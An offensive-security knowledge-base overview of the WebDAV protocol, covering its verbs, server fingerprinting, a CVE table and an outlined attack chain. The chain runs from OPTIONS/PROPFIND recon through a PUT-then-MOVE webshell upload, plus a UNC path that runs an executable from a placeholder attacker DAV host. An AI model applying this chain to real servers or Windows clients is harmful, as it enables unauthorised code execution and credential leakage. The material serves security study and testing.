---
technology: "WebDAV (Web Distributed Authoring and Versioning)"
kind: overview
audience: offensive-security
family: web-platforms
layer: "file-authoring extension layered on HTTP/HTTPS (RFC 4918) — rides the web tier's ports, no separate listener"
language: "protocol (XML bodies); server implementations in C (nginx, Apache), managed/C++ (IIS), Java (servlets), plus per-product storage backends"
standards: "RFC 4918 (2007; obsoletes RFC 2518 of 1999); DAV compliance classes 1 (read) and 2 (locking); 207 Multi-Status responses"
first-released: "1996 IETF working group; RFC 2518 in 1999, RFC 4918 in 2007"
license: "IETF royalty-free standard"
homepage: "https://datatracker.ietf.org/doc/html/rfc4918"
version: 1.0
source: "upstream-only (owner-approved 2026-12-15): aw-junaid/bug-bounty (MIT; accessed 2026-12-15) — methodologies/web technologies/WebDAV.md + resources/cheatsheets/DavTest.md — rewritten not imported; grounded against RFC 4918, Microsoft bulletin MS09-020 and MSRC/CISA records, Check Point (CVE-2025-33053) and Zscaler/Trellix (CVE-2026-21509) research, per-server upstream docs, and the vault's own davtest/cadaver tool notes"
provenance: "upstream-only (owner-approved 2026-12-15): aw-junaid/bug-bounty (MIT; accessed 2026-12-15) + RFC 4918, MS09-020/MSRC/CISA advisory records, Check Point/Zscaler/Trellix campaign research, nginx/Apache/Tomcat/IIS upstream docs, Metasploit module sources; CVE anchors verified against primary advisories at write time; rewritten, not imported"
---

# WebDAV (Web Distributed Authoring and Versioning)

> The HTTP extension that turns a web server into a file server — every PUT is an upload with no application validation in its path, every PROPFIND is a directory listing with no login page, and every Windows workstation ships a client that will run code from one.

## What it is

WebDAV is the IETF's authoring layer for HTTP (working group 1996; RFC 2518 in 1999, rewritten as RFC 4918 in 2007): it adds file-management verbs — PUT, MKCOL, COPY, MOVE, DELETE, PROPFIND, PROPPATCH, LOCK, UNLOCK — over the ports the web server already answers, with XML request bodies and 207 Multi-Status replies. It is not a separate listener; it is a method set the server's DAV module or extension agrees to serve, which is why discovering it is a one-request OPTIONS probe rather than a port scan.

The mental model: a write API grafted onto a read protocol. The application's upload defenses — multipart-form validation, extension allowlists, content sniffing — live in application code that never sees a DAV request. The server's own authorization (Basic/Digest on the DAV location, IIS authoring rules, an nginx location's access rules) is the only gate on PUT and MOVE, and the handler map in the same directory is what decides whether a written file executes. Those two questions — who can write, and does the directory execute — are the whole engagement. The client half makes the protocol bigger than its server surface: Windows ships the WebClient service (the WebDAV mini-redirector), which mounts a DAV URL as a UNC path (`\\host@ssl@443\DavWWWRoot\`) — every Windows endpoint is a machine that will authenticate to and resolve executables from an attacker-operated DAV server, the shape of the 2025–2026 in-the-wild phishing chains.

The operator takeaway: WebDAV's misconfigurations are convenience artifacts. An admin turns it on so people can "drop files here"; the write verbs inherit only server-level auth (often Basic, often nothing) while the script mappings stay armed for the site's pages — the result is a remote filesystem with execution. The server-layer surfaces (IIS's WebDAV extension and its handler ladder, Apache's mod_dav, Tomcat's servlets) are owned by the [[iis]], [[web-server-apache]] and [[tomcat]] units; this unit owns the protocol method set, the write-to-webshell chain, and the client-side delivery role.

## The anatomy that matters on an engagement

    recon:   OPTIONS /dir/               → Allow: PUT, MOVE, MKCOL...  + DAV: 1,2  (+ MS-Author-Via: DAV on IIS)
    enum:    PROPFIND /dir/  Depth: 1    → 207 Multi-Status (XML listing of the collection)
    write:   PUT /dir/a.txt              → 201 Created   (no multipart, no app validation, no AV hook)
    rename:  MOVE /dir/a.txt  → Destination: /dir/a.aspx   (extension switch; Overwrite: T/F)
    exec:    GET /dir/a.aspx             → the directory's handler map decides execution
    client:  \\ATTACKER_IP@ssl@443\DavWWWRoot\route.exe   (Windows WebClient mounting DAV as UNC)

Three structural properties drive most findings:

- **The write verbs bypass application upload logic entirely.** PUT reaches the filesystem through the server module; everything the application would have checked about an upload (extension, size, content) is not checked. Only the DAV location's authentication and the filesystem permissions stand in the way. (Multipart-form upload validation — the other direction — is the file-upload class's surface in the vulns vault; the DAV PUT path is this unit's.)
- **Whether a write becomes execution is a handler-map question, not a DAV question.** PUT `shell.txt` then MOVE to `shell.aspx` works only because the directory maps `.aspx` to a script processor — the same write-to-execution ladders the [[iis]], [[web-server-apache]] and [[tomcat]] units document for their servers.
- **The protocol's client is deployed by default on Windows.** WebClient turns DAV URLs into working directories for legitimate executables (working-directory side-loading) and into coercion targets that leak NTLM over HTTP — primitives that need no vulnerable server at all.

## Where you'll meet it

- **Legacy "drop files here" shares on IIS** — the WebDAV extension enabled for convenience on an internal or forgotten box, write verbs gated by Basic auth or nothing, script mappings still armed. The [[iis]] unit owns that server's fingerprint and execution ladder.
- **Apache with mod_dav** — a `<Location>` with `Dav On` and loose `<Limit>`/`<LimitExcept>` coverage; the [[web-server-apache]] unit owns the server. nginx's dav module is the write-only subset — PUT/MKCOL/COPY/MOVE/DELETE, no PROPFIND, not even compiled in by default — and its silence on PROPFIND is itself the fingerprint that separates it from Apache and IIS.
- **Product-native DAV endpoints** — Nextcloud/ownCloud storage (`/remote.php/webdav`, `/remote.php/dav`), AEM's CRX repository (`/crx/repository`, owned by [[aem]]), Subversion served over HTTP (mod_dav_svn, owned by [[svn]]), legacy Exchange mail folders.
- **Client-side delivery infrastructure** — your own attacker-operated DAV server hosting payloads for a WebClient-equipped victim; the 2025 internet-shortcut and 2026 Office-OLE chains documented in the methodology.

## Reading the protocol's mind

- **OPTIONS is the whole fingerprint.** The `Allow:` header names the verb set, the `DAV:` header the compliance class (`1`, `1,2`), and IIS adds `MS-Author-Via: DAV`. One request, zero side effects — always the first probe.
- **207 Multi-Status with an XML body means PROPFIND worked.** `Depth: 0` tests a single resource, `Depth: 1` lists the collection; an unexpected 403 on Depth is a proxy quirk, not a closed surface.
- **A writable directory that refuses PROPFIND is nginx.** The ngx_http_dav_module processes PUT, DELETE, MKCOL, COPY and MOVE only and is not built by default; Apache and IIS answer PROPFIND. This one difference sorts the server family before you ever look at a banner.
- **PUT a `.txt`, then MOVE it to an executable extension, is the canonical filter bypass** — a write filter that gates PUT of `.aspx` but never checks the Destination of a MOVE is a filter you step around, not a restriction (davtest's `-move` mode automates exactly this).
- **MOVE/COPY semantics:** the `Destination:` header wants a full URI on most servers, `Overwrite: T/F` controls replacement, and a 201/204 answer proves the namespace operation succeeded without ever touching a file body — the cleanest write-capability PoC short of a payload.
- **`\\host@ssl@443\DavWWWRoot\` is WebClient UNC syntax** — `@ssl@443` forces TLS on 443, `DavWWWRoot` names the share root. Seeing it in a lure file means a client-side DAV chain, not a server finding.

## Verified CVE quick table

| Surface | CVE | What it gives an attacker | Fixed |
|---|---|---|---|
| Windows WebClient / `.url` shortcuts | CVE-2025-33053 | code execution from an attacker WebDAV share via working-directory side-load of `iediagcmd.exe`'s children (CWE-73, CVSS 8.8, exploited in the wild) | June 10, 2025; CISA KEV |
| Microsoft Office OLE handling | CVE-2026-21509 | security-feature bypass: embedded OLE object fetches next stage over WebDAV with no macros (APT28/UAC-0001 in the wild) | OOB 2026-01-26; CISA KEV |
| IIS 5.1/6.0 WebDAV extension | CVE-2009-1535 | authentication bypass via `%c0%af` path confusion, bounded by the anonymous account's filesystem rights (MS09-020) | June 2009 |
| IIS 6.0 WebDAV PROPFIND | CVE-2017-7269 | pre-auth RCE on EOL Server 2003 R2 — owned in depth by [[iis]] | EOL, unpatched |

## Where to go next

[[webdav-bug-bounty|WebDAV bug bounty methodology]] — method and auth mapping per server, the davtest/cadaver write-to-execution workflow, the IIS 6.0 auth-bypass era, and the client-side delivery chains (CVE-2025-33053, CVE-2026-21509).
